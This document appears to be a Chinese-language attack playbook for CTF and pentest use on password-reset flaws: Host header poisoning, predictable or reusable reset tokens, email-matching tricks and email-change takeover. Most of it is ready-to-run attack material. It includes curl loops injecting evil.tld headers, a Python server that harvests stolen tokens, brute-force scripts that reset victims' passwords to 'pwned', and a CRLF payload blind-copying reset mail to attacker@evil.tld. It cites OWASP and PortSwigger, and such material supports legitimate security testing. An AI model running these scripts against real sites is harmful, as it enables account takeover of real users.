---
title: 密码重置链路漏洞（含 Host 头投毒）
categories: ["web"]
topics: ["密码重置", "Host 头投毒", "重置令牌", "账号接管"]
signals: ["forgot", "reset_token", "X-Forwarded-Host", "password_reset", "email"]
load_when: 目标提供忘记密码/重置令牌/邮箱改绑流程，或响应中 reset 链接可由 Host 头影响时
---

# 密码重置链路漏洞（含 Host 头投毒）

> **适用版本**：通用 Web / Laravel 5.x-10.x / Django 3.x-5.x / Spring Boot 2.x-3.x / Rails 6.x-7.x；CTF 常见于 `forgot.php`、`reset?token=`、`/api/password/reset`
> **最后更新**：2026-12-06
> **覆盖**：Host 头投毒重置链接、邮箱大小写/子串匹配、token 可预测与弱随机、token 未绑定用户、复用与不失效、重置后旧会话存活、响应泄露 token、邮箱改绑链路接管
> **参考**：PortSwigger Password Reset Poisoning、OWASP Forgot Password Cheat Sheet、CWE-640

**目录**
- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

第一信号：**重置邮件里的链接主机名来自请求头**。向 `/forgot` 发请求时插入 `Host: attacker.tld` 或 `X-Forwarded-Host`，若返回的提示/邮件/响应体中出现 `https://attacker.tld/reset?token=...`，即为 Host 头投毒（**需实测**：必须有真实邮件投递或调试端点回显邮件）。

第二信号：**重置端点接受任意 email 参数且响应差异明显**——`{"msg":"sent"}` vs `{"msg":"user not found"}` 直接构成用户枚举；时间差（DB 命中 vs 未命中）也可枚举。

第三信号：**token 形如 `md5(email)`、`base64(email:timestamp)`、6 位数字**。可预测即可直接构造受害者 token，跳过整个投毒链。

5 分钟命令清单（bash）：

```bash
BASE=http://T
# 1. 触发重置，观察是否回显 token / 邮件内容
curl -s -i -d 'email=victim@T' "$BASE/forgot" | tee /tmp/forgot.txt
# 2. Host 投毒：替换 Host 与代理头
for h in evil.tld "evil.tld:80"; do
  curl -s -d 'email=victim@T' -H "Host: $h" "$BASE/forgot" | grep -o 'https\?://[^"<> ]*reset[^"<> ]*'
done
for h in "X-Forwarded-Host: evil.tld" "X-Host: evil.tld" "X-Forwarded-Server: evil.tld" "Forwarded: host=evil.tld"; do
  curl -s -d 'email=victim@T' -H "$h" "$BASE/forgot" | grep -o 'https\?://[^"<> ]*reset[^"<> ]*'
done
# 3. 枚举与大小写/子串匹配
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' -d 'email=admin@T' "$BASE/forgot"
curl -s -o /dev/null -w '%{http_code} %{time_total}\n' -d 'email=ADMIN@T' "$BASE/forgot"
curl -s -d 'email=admin@T.evil.tld' "$BASE/forgot"
# 4. token 复用：同一 token 连续用两次
curl -s -i -d 'token=TOK&password=new1' "$BASE/reset" | head -n 1
curl -s -i -d 'token=TOK&password=new2' "$BASE/reset" | head -n 1
```

| 现象 | 推断 |
| --- | --- |
| 响应/邮件中 host 等于注入值 | Host 头投毒成立（需邮件实际投递验证） |
| 同一 token 第二次仍 200 | token 未一次性销毁 |
| `admin@T` 与 `ADMIN@T` 都被接受 | 大小写不敏感匹配（可能多账号/唯一约束异常） |
| 提交 `admin@T` 时错误信息含 `admin@T.evil.tld` 相关片段 | 子串/后缀匹配缺陷 |
| 重置成功后旧 `Set-Cookie` 仍能访问 | 重置不吊销会话 |
| 响应 JSON 含 `token` 或 `reset_url` | 调试信息泄露，直接利用 |
| token 为 6 位数字且无速率限制 | 可爆破（10^6） |

## 核心知识点

### 1. Host 头投毒重置链接的完整机理

应用生成重置链接时常用“请求 Host”拼接绝对 URL：

```php
$link = "http://" . $_SERVER['HTTP_HOST'] . "/reset?token=" . $token;
```

或框架的 `url()->to('/reset')`、`request.build_absolute_uri()`、`request.host_url`——当 `ALLOWED_HOSTS`/`TrustedHostMiddleware` 配置为 `*` 或未配置时，全部可被客户端头控制。攻击者让受害者邮箱收到一封**指向攻击者域名**的重置邮件；受害者（或邮件安全扫描器）点开链接，token 出现在攻击者服务器日志里，随后攻击者用该 token 在真实站点重置密码。

关键点：**受害者不需要真的点开并输入新密码**——很多场景只要邮件安全网关/反病毒沙箱预取链接（link scanner）就够了。这是 PortSwigger 实验室里经典的“不需要用户交互”变体。

### 2. 邮箱匹配的三种实现缺陷

- **大小写不敏感但数据库唯一约束大小写敏感**：注册 `Victim@T`，重置时提交 `victim@T`，某些实现会新建/匹配到不同记录，导致重置的是“另一条记录”或在多账号间串号。
- **子串/前缀匹配**（`LIKE '%email%'`、`strpos`、`endsWith`）：提交 `victim@T` 可能命中 `x_victim@T`；反之提交 `victim@T.attacker.tld` 若用 `str_starts_with` 校验则通过，邮件却发给攻击者（若后续投递用数据库里的原始记录则不同）。
- **邮箱未规范化**：`+tag` 别名、Unicode 同形字符、尾随空格、`\r\n`（头注入）、多重 `@`。

CTF 里常见组合：验证用 `LIKE` 模糊匹配定位用户，投递时用 `explode('@')` 取域，攻击者用 `victim@T@evil.tld` 让验证命中 `victim@T` 而投递到 `evil.tld`。

### 3. token 生成缺陷

- **弱随机**：`rand(100000,999999)`、`mt_rand`、`time()`、`uniqid()`（基于微秒）、`md5($email)`、`sha1($user_id)`。
- **可推导**：`md5(email.timestamp)` 已知邮箱与大致时间即可离线枚举（秒级时间戳窗口几百次）。
- **无熵/短长度**：6 位数字、8 位 hex 且无速率限制。
- **无绑定**：token 只是“重置凭证”，不校验提交时的 email，导致拿到任意 token 即可重置**任意**账号（若重置端点还接受 `email` 参数则更直接）。
- **token 与用户弱关联**：`base64(user_id)`，改 user_id 即重置他人。

### 4. token 生命周期缺陷

- **可复用**：重置成功后不删除 token，同一链接可反复改密（CTF 高频）。
- **不过期**：无 `expires_at`，历史邮件永久有效。
- **不因新请求失效**：连续申请多次，所有旧 token 同时有效（攻击面放大：投毒一次即长期可用）。
- **不因密码变更失效**：改密后 token 仍在，攻击者可二次接管。
- **存储位置不当**：token 存在 URL 且被日志/CDN/Referer 记录；`Referrer-Policy` 缺失导致 token 通过外链图片泄露。

### 5. 重置后的会话与凭据残留

安全的实现要求：改密后**吊销该用户所有会话**、吊销所有未使用 token、记录审计事件。缺陷表现：

- 旧 `Set-Cookie` 仍能访问 `/profile`（会话未吊销）；
- 已登录攻击者会话在受害者改密后仍存活（等同持久化后门）；
- "记住我"持久 cookie（`remember_me`）未被清除，改密无效。

### 6. 响应泄露与旁路

- 调试模式下 `/forgot` 直接返回 `{"token":"..."}` 或把邮件写入 `storage/logs/laravel.log`（可配合 LFI 读取）；
- 邮件队列面板（`/mailhog`、`/__debug__`、`/telescope`）暴露 token；
- 错误页 stack trace 含 token 变量；
- 通过 `/api/reset/status?token=` 之类端点做 token 有效性预言机。

### 7. 邮箱改绑链路接管

比重置更隐蔽的路径：先用低权限账号登录 → 改绑邮箱接口未校验当前密码/未二次验证 → 绑定受害者邮箱 → 走“忘记密码”把重置信发到受害者邮箱（此时受害者收到的邮件是真实的，host 也正确）→ 但账号仍是攻击者的。或反向：改绑到攻击者邮箱后，用重置流程获得受害者账号控制权（若改绑接口存在 IDOR/未校验归属）。

## 攻击链与解题流程

### Step 1 — 摸清重置流程与参数

**目的**：确定端点、参数名、响应形态、是否有 CSRF、是否回显 token。

**命令**：

```bash
BASE=http://T
curl -s "$BASE/forgot" | grep -Ei 'form|input|name=' | head -n 30   # 找参数名
curl -s -i -d 'email=me@T' "$BASE/forgot"                            # 正常请求基线
curl -s -i -d 'email=notexist@T' "$BASE/forgot"                      # 对比差异
```

**前提**：能访问目标；有一个已注册邮箱（CTF 常给）。

**失败分支**：
- 端点需要 CSRF token → 先 GET 取 token 再带上（`grep -o 'name="csrf[^"]*" value="[^"]*"'`）。
- 需要验证码 → 转测 Step 4（token 缺陷）而非投毒链。
- 端点 404 → 用 `ffuf` 枚举 `/reset`、`/password/forgot`、`/api/v1/auth/forgot` 等。

### Step 2 — Host 头投毒验证

**目的**：确认重置链接的 host 来自请求头。

**命令**：

```bash
for hdr in "Host: evil.tld" "X-Forwarded-Host: evil.tld" "X-Forwarded-Server: evil.tld" \
           "X-Original-URL: http://evil.tld/" "Forwarded: host=evil.tld" "X-Host: evil.tld"; do
  echo "### $hdr"
  curl -s -d 'email=victim@T' -H "$hdr" "$BASE/forgot" \
    | grep -Eo 'https?://[^"<> ]+' | sort -u
done
```

**判读**：响应体/邮件中出现 `evil.tld` 即**已验证**投毒点。若响应无回显，进入“盲投毒”：真实发一封到自己的邮箱，检查邮件正文 host。

**前提**：能收到自己邮箱的邮件（CTF 常用 mailcatcher），或目标有调试/队列面板。

**失败分支**：
- 框架启用 `ALLOWED_HOSTS` 严格校验 → 请求被 400 拒绝，说明已防护（记录为安全）。
- 只信任 `X-Forwarded-Host` 而代理层已覆盖该头 → 尝试绝对 URI 混淆：`GET http://evil.tld/forgot HTTP/1.1` + `Host: T`（部分框架取绝对 URI 的 host）。
- 邮件模板使用硬编码域名 → 转 Step 3/4。

### Step 3 — 诱导受害者/扫描器触发并截获 token

**目的**：让带 `evil.tld` 的重置链接被访问，token 落入攻击者服务器。

**命令**（攻击者侧最小 HTTP 收集器）：

```python
# 收 token 的极简服务器：python3 collect.py 8080
import http.server, socketserver, sys, urllib.parse
class H(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        q = urllib.parse.parse_qs(u.query)
        tok = q.get('token', q.get('code', ['']))
        print("[HIT]", self.path, "UA=", self.headers.get('User-Agent'))
        if tok:
            with open('tokens.txt', 'a') as f:
                f.write(tok[0] + "\n")
        self.send_response(200); self.end_headers(); self.wfile.write(b'ok')
    def log_message(self, *a): pass
socketserver.TCPServer(("0.0.0.0", int(sys.argv[1])), H).serve_forever()
```

触发方式优先级：目标自带的“预览邮件”功能 → 邮件安全网关自动抓取（真实场景）→ CTF 模拟 bot 访问受害者邮箱/点击。

**前提**：投毒成功（Step 2）、token 与 host 无关（否则攻击者域上的 token 无法在真实站点使用——需同站 cookie/子域才可能）。

**失败分支**：token 绑定了 host 或签名（HMAC 含 host）→ 该 token 在真实站点无效，改为“受害者收到邮件后用真实站点重置”，攻击者通过 XSS/会话窃取替代。

### Step 4 — token 可预测性与爆破

**目的**：跳过投毒，直接构造或爆破受害者 token。

**命令**：

```bash
# a) 观察自己请求得到的 token 格式与相关性
for i in 1 2 3; do curl -s -d 'email=me@T' "$BASE/forgot" | grep -Eo '[a-f0-9]{16,64}|[A-Za-z0-9_-]{20,}'; done
# b) 若为 md5(email) 直接验证
printf 'victim@T' | md5sum
# c) 若为 6 位数字，爆破（注意速率）
seq -w 0 999999 | xargs -P 20 -I{} curl -s -o /dev/null -w '%{http_code} {}\n' \
   -d 'token={}&email=victim@T&password=pwned' "$BASE/reset" | grep -v '^4'
```

**前提**：token 在响应/邮件中可见（至少对自己的账号可见），用于推断格式。

**失败分支**：token 为 128 位随机 → 爆破不可行，转 Step 5 生命周期与绑定缺陷。

### Step 5 — 生命周期、绑定与接管收尾

**目的**：在拿到 token（或拿到受害者账号后可改密）之后，最大化控制权并验证缺陷。

**命令**：

```bash
# a) token 复用
curl -s -o /dev/null -w '1st=%{http_code}\n' -d 'token=TK&password=a' "$BASE/reset"
curl -s -o /dev/null -w '2nd=%{http_code}\n' -d 'token=TK&password=b' "$BASE/reset"
# b) token 是否绑定用户：把同一 token 配另一个 email 提交
curl -s -o /dev/null -w 'cross=%{http_code}\n' -d 'token=TK&email=other@T&password=c' "$BASE/reset"
# c) 改密后旧会话是否失效（auth.txt 为改密前保存的 cookie jar）
curl -s -o /dev/null -w 'old_session=%{http_code}\n' -b auth.txt "$BASE/profile"
# d) 改密后旧 token 是否仍有效
curl -s -o /dev/null -w 'old_token=%{http_code}\n' -d 'token=TK&password=d' "$BASE/reset"
```

**前提**：已获得至少一个有效 token（自己的或受害者的）。

**失败分支**：全部返回 4xx → 记录“该点已防护”，转查邮箱改绑链路（第 7 节知识点）。

## 常见变体与绕过

- **Host 头白名单绕过**：`Host: T.evil.tld`（后缀匹配）、`Host: evil.tld#T`、`Host: T@evil.tld`、`Host: evil.tld:443@T`、多重 `Host` 头（代理取首个、应用取末个）。
- **绝对 URI 投毒**：`GET http://evil.tld/forgot HTTP/1.1` + `Host: T`；某些框架优先用 request-line 的 authority。
- **`X-Forwarded-*` 链**：`X-Forwarded-Host`、`X-Forwarded-Server`、`X-Original-Host`、`X-HTTP-Host-Override`、`X-Rewrite-URL`。
- **大小写/子串匹配**：`victim@T` → `Victim@T`、`victim@t`、`victim@T `（尾空格）、`victim@T\n`（CRLF 头注入，把 `Bcc:` 塞进邮件头）。
- **多 `@` 与域混淆**：`victim@T@evil.tld`、`victim@evil.tld@T`，取决于验证与投递分别用哪段。
- **token 放进其他用户上下文**：`/reset?token=X&user=victim`，服务端以 `user` 为准。
- **重置链跳转污染**：重置成功后 302 到 `next` 参数，配合开放重定向窃取新会话。
- **邮件头注入**：`email=victim@T%0d%0aBcc:attacker@evil.tld`，让受害者收到原样邮件但密送攻击者（若使用原始 `mail()`）。
- **前端校验缺失**：只在前端校验 email 存在性，直接改包提交任意邮箱。
- **重置接口方法混淆**：GET 触发重置（`<img src=/reset?token=>`）造成 CSRF 式改密。

## 工具与脚本模板

### 依赖与版本

| 工具 | 版本 | 用途 |
| --- | --- | --- |
| curl | 7.68+ / 8.x | 头部投毒、响应差异对比 |
| Burp Suite | 2023.x+ | 拦截改包、Intruder 爆破 token |
| ffuf | 2.1.0 | 端点枚举（`/forgot`、`/reset`、`/api/*`） |
| Python | 3.9+ | 时间戳推导、token 爆破、收集器 |
| requests | 2.28+ | 自动化脚本 |
| mailcatcher / MailHog | 0.7 / 1.0.1 | 本地接收邮件验证投毒结果 |

### 模板 1：Host 头投毒批量探测

```python
#!/usr/bin/env python3
# 用途：枚举可用于污染重置链接的头部，打印响应中的绝对 URL
# 用法：python3 host_poison.py http://T/forgot victim@T evil.tld
import sys, re, requests

url, email, evil = sys.argv[1:4]
headers_list = [
    {"Host": evil}, {"Host": f"{evil}:443"}, {"Host": f"T.{evil}"},
    {"X-Forwarded-Host": evil}, {"X-Forwarded-Server": evil},
    {"X-Original-URL": f"http://{evil}/"}, {"X-Rewrite-URL": f"http://{evil}/"},
    {"X-HTTP-Host-Override": evil}, {"Forwarded": f"host={evil}"},
]
pat = re.compile(r'https?://[^\s"\'<>]+')
for h in headers_list:
    try:
        r = requests.post(url, data={"email": email}, headers=h, timeout=10)
        hits = {u for u in pat.findall(r.text) if evil in u}
        flag = "HIT " if hits else "    "
        print(f"{flag}{list(h)[0]:22} {r.status_code} {sorted(hits)[:2]}")
    except Exception as e:
        print(f"ERR {list(h)[0]:22} {e}")
```

### 模板 2：时间戳型 token 推导（md5(email + time)）

```python
#!/usr/bin/env python3
# 用途：当 token == md5(email+timestamp) 时枚举时间窗口生成候选
# 用法：python3 token_brute.py victim@T 2026-12-06T00:00:00 3600
import sys, hashlib, datetime, requests

email, t0, span = sys.argv[1], sys.argv[2], int(sys.argv[3])
start = int(datetime.datetime.fromisoformat(t0).timestamp())
base = "http://T/reset"
found = False
for ts in range(start, start + span):
    for tmpl in (f"{email}{ts}", f"{ts}{email}", f"{email}:{ts}", f"{email}|{ts}"):
        tok = hashlib.md5(tmpl.encode()).hexdigest()
        r = requests.post(base, data={"token": tok, "email": email, "password": "pwned"}, timeout=5)
        if r.status_code == 200 and "invalid" not in r.text.lower():
            print("[FOUND]", tok, tmpl); found = True; break
    if found: break
print("done" if found else "not found in window")
```

## 易错点与验证

| 易错点 | 症状 | 验证方法 |
| --- | --- | --- |
| 只看响应体不含 `evil.tld` 就断定无投毒 | 漏报盲投毒 | 用自己邮箱实际收信，检查邮件正文链接的 host |
| 把“响应 200 且无差异”当作无用户枚举 | 漏报时间盲注 | 用 `curl -w '%{time_total}'` 做 30 次采样，比较均值与方差 |
| token 爆破时不控制速率 | 触发封禁/账号锁定，或得出“不可爆破”的错判 | 先测 100 次看是否 429/锁定，再决定并发（`-P` 值） |
| 复现 Host 投毒后直接用该 token 访问真实站点 | 失败，误判“投毒无效” | 若 token 与 host 绑定（HMAC），改为让受害者用真实站点重置再窃取会话 |
| 大小写测试只用同一账号 | 无法区分“不敏感匹配”与“数据库有两条记录” | 用两个仅大小写不同的邮箱注册，观察是否可共存 |
| 改密后只用同一 `requests.Session()` 测旧会话 | 客户端已清 cookie，误判已吊销 | 保存改密前的 `cookies=` 字符串，用裸请求重放 |
| 忽略 token 在日志/Referer 泄露 | 漏报“无需投毒”的利用路径 | 重置页加载外链图片，检查外链服务器是否收到含 token 的 Referer |
| 只测 `/forgot` 不测改绑/邀请/激活流程 | 漏报同类缺陷 | 对 `/change-email`、`/invite`、`/activate` 做同样的 Host 投毒测试 |

## 进阶方向

- **签名链接与 host 绑定**：Laravel `signedRoute` 含 host 参与签名时会阻止投毒；审计签名参数构造可发现绕过。
- **密码重置 → 账号接管链**：重置后旧 session 存活 + “记住我”token 不清除 → 攻击者长期驻留；配合 2FA 关闭接口形成完整接管。
- **多租户重置串号**：`/t/{tenant}/forgot` 中 tenant 未参与 token 校验，跨租户重置。
- **邮件解析器差异**：不同邮件客户端对多个 `@`、Unicode 域、`%00` 的处理差异，导致验证与投递目标不一致。
- **重置 token 与缓存**：CDN 缓存带 token 的 302，导致一人重置全部人可见。

## 参考来源

1. PortSwigger - Password reset broken logic / poisoning — https://portswigger.net/web-security/authentication/other-mechanisms（访问于 2026-12-06）
2. OWASP Forgot Password Cheat Sheet — https://cheatsheetseries.owasp.org/cheatsheets/Forgot_Password_Cheat_Sheet.html（访问于 2026-12-06）
3. OWASP WSTG - Testing for Account Enumeration — https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/03-Identity_Management_Testing/04-Testing_for_Account_Enumeration_and_Guessable_User_Account.html（访问于 2026-12-06）
4. CWE-640: Weak Password Recovery Mechanism — https://cwe.mitre.org/data/definitions/640.html（访问于 2026-12-06）
5. PortSwigger - Host header attacks — https://portswigger.net/web-security/host-header（访问于 2026-12-06）
6. OWASP - Host Header Injection — https://owasp.org/www-community/attacks/Host_Header_Injection（访问于 2026-12-06）
7. Django ALLOWED_HOSTS 文档 — https://docs.djangoproject.com/en/5.0/ref/settings/#allowed-hosts（访问于 2026-12-06）
8. Rails ActionMailer 默认 URL 选项 — https://guides.rubyonrails.org/action_mailer_basics.html（访问于 2026-12-06）
9. NIST SP 800-63B 认证与恢复要求 — https://pages.nist.gov/800-63-3/sp800-63b.html（访问于 2026-12-06）
